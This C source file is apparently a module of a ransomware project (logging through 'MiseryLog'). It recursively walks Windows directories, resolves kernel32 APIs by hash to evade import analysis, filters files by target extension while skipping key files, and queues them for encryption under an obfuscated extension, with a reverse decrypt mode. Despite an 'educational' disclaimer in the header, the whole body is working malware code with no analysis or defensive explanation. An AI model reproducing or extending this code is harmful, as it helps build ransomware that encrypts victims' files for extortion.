/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "fops_internal.h"
#include "fops_log.h"
#include "../ncrypt/resolver.h"
#include <shlobj.h>
#include <stdio.h>
#include <string.h>

typedef HANDLE (WINAPI *tFindFirstFileExW)(
    LPCWSTR, FINDEX_INFO_LEVELS, LPVOID, FINDEX_SEARCH_OPS, LPVOID, DWORD);
typedef BOOL   (WINAPI *tFindNextFileW)(HANDLE, LPWIN32_FIND_DATAW);
typedef BOOL   (WINAPI *tFindClose)(HANDLE);
typedef DWORD  (WINAPI *tGetFileAttributesA)(LPCSTR);

static FARPROC TvResolve(DWORD hash) {
    FARPROC p = RslrResolve(H_MOD_KERNEL32, hash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, hash);
    return p;
}

extern void FopsEnqueue(FILEOPS_CTX *ctx, const WCHAR *fullPath);
extern bool FopsIsTargetExtension(const char *path);
extern bool FopsIsKeyFilePath(const char *path);

void FopsTraverseRecursive(FILEOPS_CTX *ctx, const WCHAR *dir, int depth) {
    if (depth > MAX_DEPTH) return;
    if (ctx->config.pfnShouldSkip && ctx->config.pfnShouldSkip(dir)) return;

    tFindFirstFileExW pFindFirst = (tFindFirstFileExW)(void *)TvResolve(H_FN_FINDFIRSTFILEEXW);
    tFindNextFileW    pFindNext  = (tFindNextFileW)(void *)TvResolve(H_FN_FINDNEXTFILEW);
    tFindClose        pFindClose = (tFindClose)(void *)TvResolve(H_FN_FINDCLOSE);
    tGetFileAttributesA pGetAttr = (tGetFileAttributesA)(void *)TvResolve(H_FN_GETFILEATTRIBUTESA);

    if (!pFindFirst || !pFindNext || !pFindClose) return;

    WCHAR pattern[FILEOPS_MAX_PATH];
    _snwprintf(pattern, FILEOPS_MAX_PATH - 1, L"%s\\*", dir);

    WIN32_FIND_DATAW fd;
    HANDLE hFind = pFindFirst(pattern, FindExInfoStandard, &fd, FindExSearchNameMatch, NULL, 0);
    if (hFind == INVALID_HANDLE_VALUE) {
        char narrowDir[FILEOPS_MAX_PATH];
        WideCharToMultiByte(CP_UTF8, 0, dir, -1, narrowDir, sizeof(narrowDir), NULL, NULL);
        MiseryLog(MISERY_LOG_WARN, "FileOps: Cannot open dir: %s (err: %lu)", narrowDir, GetLastError());
        return;
    }

    do {
        if (!wcscmp(fd.cFileName, L".") || !wcscmp(fd.cFileName, L"..")) continue;

        if ((fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) &&
            !(ctx->config.flags & FILEOPS_FLAG_FOLLOW_SYMLINKS)) {
            continue;
        }

        WCHAR full[FILEOPS_MAX_PATH];
        int written = _snwprintf(full, FILEOPS_MAX_PATH - 1, L"%s\\%s", dir, fd.cFileName);
        if (written < 0 || written >= (int)(FILEOPS_MAX_PATH - 1)) continue;

        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            FopsTraverseRecursive(ctx, full, depth + 1);
        } else {
            char narrow[FILEOPS_MAX_PATH];
            if (WideCharToMultiByte(CP_UTF8, 0, full, -1, narrow, sizeof(narrow), NULL, NULL) <= 0)
                continue;

            if (ctx->config.decryptMode) {
                const char *encPos = NULL;
                for (const char *p = narrow; *p; p++) {
                    char _ee[ENC_EXT_LEN + 1]; FopsGetEncExt(_ee);
                    if (*p == '.' && _strnicmp(p, _ee, ENC_EXT_LEN) == 0) encPos = p;
                    SecureZeroMemory(_ee, sizeof(_ee));
                }
                if (!encPos || encPos[ENC_EXT_LEN] != '\0') continue;

                char origPath[FILEOPS_MAX_PATH];
                strncpy(origPath, narrow, sizeof(origPath) - 1);
                origPath[sizeof(origPath) - 1] = '\0';
                *(origPath + (encPos - narrow)) = '\0';

                if (pGetAttr && pGetAttr(origPath) != INVALID_FILE_ATTRIBUTES) {
                    MiseryLog(MISERY_LOG_INFO, "FileOps: Decrypt overwrite: %s (original exists)", origPath);
                }
                FopsEnqueue(ctx, full);
            } else {
                if (FopsIsKeyFilePath(narrow)) continue;
                if (!FopsIsTargetExtension(narrow)) continue;

                char encPath[FILEOPS_MAX_PATH];
                size_t pathLen = strlen(narrow);
                if (pathLen > FILEOPS_MAX_PATH - ENC_EXT_LEN - 1) continue;
                char _ee2[ENC_EXT_LEN + 1]; FopsGetEncExt(_ee2);
                memcpy(encPath, narrow, pathLen);
                memcpy(encPath + pathLen, _ee2, ENC_EXT_LEN);
                encPath[pathLen + ENC_EXT_LEN] = '\0';
                SecureZeroMemory(_ee2, sizeof(_ee2));
                if (pGetAttr && pGetAttr(encPath) != INVALID_FILE_ATTRIBUTES) continue;

                FopsEnqueue(ctx, full);
            }
        }
    } while (pFindNext(hFind, &fd));
    pFindClose(hFind);
}
